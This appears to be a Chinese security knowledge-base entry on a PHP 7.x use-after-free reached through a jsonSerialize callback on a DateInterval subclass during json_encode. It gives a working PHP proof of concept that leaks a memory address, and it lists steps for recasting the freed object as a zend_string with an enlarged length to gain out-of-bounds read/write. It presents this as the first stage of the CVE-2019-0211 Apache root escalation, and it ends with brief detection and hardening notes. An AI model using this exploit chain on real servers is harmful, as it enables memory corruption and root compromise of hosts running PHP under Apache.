---
id: binary-pwn-php-jsonserialize-dateinterval-object-uaf-zend-string-arbitrary-rw
title: PHP 7.x json_encode/jsonSerialize 回调中 unset 同引用数组触发对象 UAF：$this 仍指向已释放 zend_object，转 zend_string 扩 len 得越界读写
type: scenario
domain: binary
path: binary/pwn
technique: php-jsonserialize-dateinterval-object-uaf-zend-string-arbitrary-rw
tags:
- pwn
- php
- zend
- uaf
- json-encode
- jsonserialize
- dateinterval
- zend-string
- arbitrary-read-write
cve: []
affected_versions: PHP 7.x（原文：PHP 7.x 中的 0day UAF；称 PHP 5.x 似乎也行得通）
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1336
  verified_at: '2026-12-16T23:46:13+08:00'
  notes: 已对照原文全文与 3 张图核对：X extends DateInterval implements JsonSerializable、jsonSerialize 内 unset($y[0]) 后 $p=$this->y、json_encode([1234=>&$y]) 触发对象 UAF、转 zend_string 递增 len 得越界读写、用于 Apache worker 任意读写均与原文一致；原文明确写 PHP 7.x 0day UAF（PHP 5.x 似乎也行得通），affected_versions 保留；无来源 URL/比赛名；dedup 复核仅 related 候选非同链。
url: /docs/binary/pwn/binary-pwn-php-jsonserialize-dateinterval-object-uaf-zend-string-arbitrary-rw/
draft: false
kb_aliases:
- PHP jsonSerialize UAF
- DateInterval JsonSerializable UAF
- json_encode 回调 unset 释放对象
- zend_object UAF 转 zend_string
- zend_string len 越界读写
- PHP 7 0day UAF 原语
---

## 一句话结论

PHP 7.x 中，继承 `DateInterval` 并实现 `JsonSerializable` 的对象在 `json_encode` 的 `jsonSerialize()` 回调里把同引用数组 `unset($y[0])` 释放掉自己后，`$this` 仍可读写这块已释放内存（对象 UAF）；把该内存当 `zend_string` 用时递增其 `len` 字段即可让字符串越过 PHP 堆边界，获得越界读/写原语（原文即用它在 Apache worker 内读到 SHM 与 `all_buckets`）。

## 原理

- 触发结构：`class X extends DateInterval implements JsonSerializable { public function jsonSerialize() { global $y,$p; unset($y[0]); $p = $this->y; return $this; } }`，并以 `json_encode([1234 => &$y])` 调用（`$y = [new X('PT1S')]`，数组按引用传入）。
- `json_encode` 遍历含引用数组时调用对象的 `jsonSerialize()`；回调里 `unset($y[0])` 释放了 $y[0] 指向的 X 实例，但 json_encode 仍持有 `$this`，返回后继续对已释放的 zend_object 操作 → use-after-free。
- 释放后的 `$this` 可继续使用其属性（read/write after free）：`$p = $this->y` 把读到的内存值（原为对象属性/地址）赋给全局 `$p`，PoC 用它打印 `dechex($p)` 验证/泄露地址。
- 进一步可把 `zend_object` 的内存重解释为 `zend_string`（结构 `{gc, h, len, val[1]}`）：`len` 存放字符串长度，递增 `len` 就能让该字符串的读写范围越出 PHP 堆，访问堆后面的共享内存（scoreboard SHM、Apache `all_buckets` 等），转成任意读/写原语。
- 原文称该 UAF 是 PHP 7.x 的 0day、PHP 从未就此回应（测试时未修复），并被用作 CVE-2019-0211 Apache 本地 root 提权链的第一步。

## 触发条件

- PHP 7.x（原文；PHP 5.x 疑似同样可触发），可执行任意 PHP 代码并可调用 `json_encode`。
- 能定义继承 `DateInterval` 并实现 `JsonSerializable` 的类，且 `json_encode` 调用时对象位于被引用的数组中。
- 潜在需配合堆 groom 把释放的 zend_object 内存替换/改造成 zend_string 结构（原文未展开该步）。

## 利用步骤

1. 定义 `X extends DateInterval implements JsonSerializable`，在 `jsonSerialize()` 中 `unset($y[0]); $p = $this->y; return $this;`。
2. `get_aslr()`：`$p=0; $y=[new X('PT1S')]; json_encode([1234 => &$y]);` 打印 `$p` 验证 UAF 与地址泄露。
3. 进一步把释放后的对象内存转换为 zend_string（可被分配覆盖为同尺寸 zend_string），修改 `len` 字段放大读写范围。
4. 借越界读写读取 `/proc/self/maps`、定位 Apache SHM 与 `all_buckets`，衔接 CVE-2019-0211 提权链。

## PoC

```php
<?php
class X extends DateInterval implements JsonSerializable
{
  public function jsonSerialize()
  {
    global $y, $p;
    unset($y[0]);      // 释放 $y[0] 的 X 实例，但 $this 仍指向该内存
    $p = $this->y;     // UAF 读取，得到地址/内存值
    return $this;
  }
}
function get_aslr()
{
  global $p, $y;
  $p = 0;
  $y = [new X('PT1S')];
  json_encode([1234 => &$y]);
  print("ADDRESS: 0x" . dechex($p) . "\n");
  return $p;
}
get_aslr();
```

## 变体与关联

- 关联：[[pentest-privilege-escalation-apache-httpd-cve-2019-0211-scoreboard-bucket-oob-root]]（本原语的典型用途：在 Apache worker 中获得任意读写后打 scoreboard bucket 越界）。
- 关联：[[binary-pwn-php-zend-assign-dim-side-effect-uaf-arbitrary-rw]]（另一条 PHP Zend VM UAF→fakeZval/fake zend_string 任意读写路线，机制不同）。
- 边界：高版本 PHP 若修复该 UAF 则失效；对象 UAF 到 zend_string 的转换依赖堆布局（需 groom，原文未给完整步骤）。

## 检测与防御

- 修复：升级 PHP 至不受影响版本；审慎使用 `JsonSerializable` + `json_encode` 的引用/回调组合。
- 加固：PHP-FPM 进程池隔离、最小权限；用 seccomp/AppArmor 限制 php 进程读取 `/proc/self/maps` 或跨内存读写。
- 检测：PHP 进程长时间驻留并读取 `/proc/self/maps`、`json_encode` 调用中嵌套 `unset` 触发异常内存访问（segfault / heap corruption 日志）；Apache worker 异常崩溃。
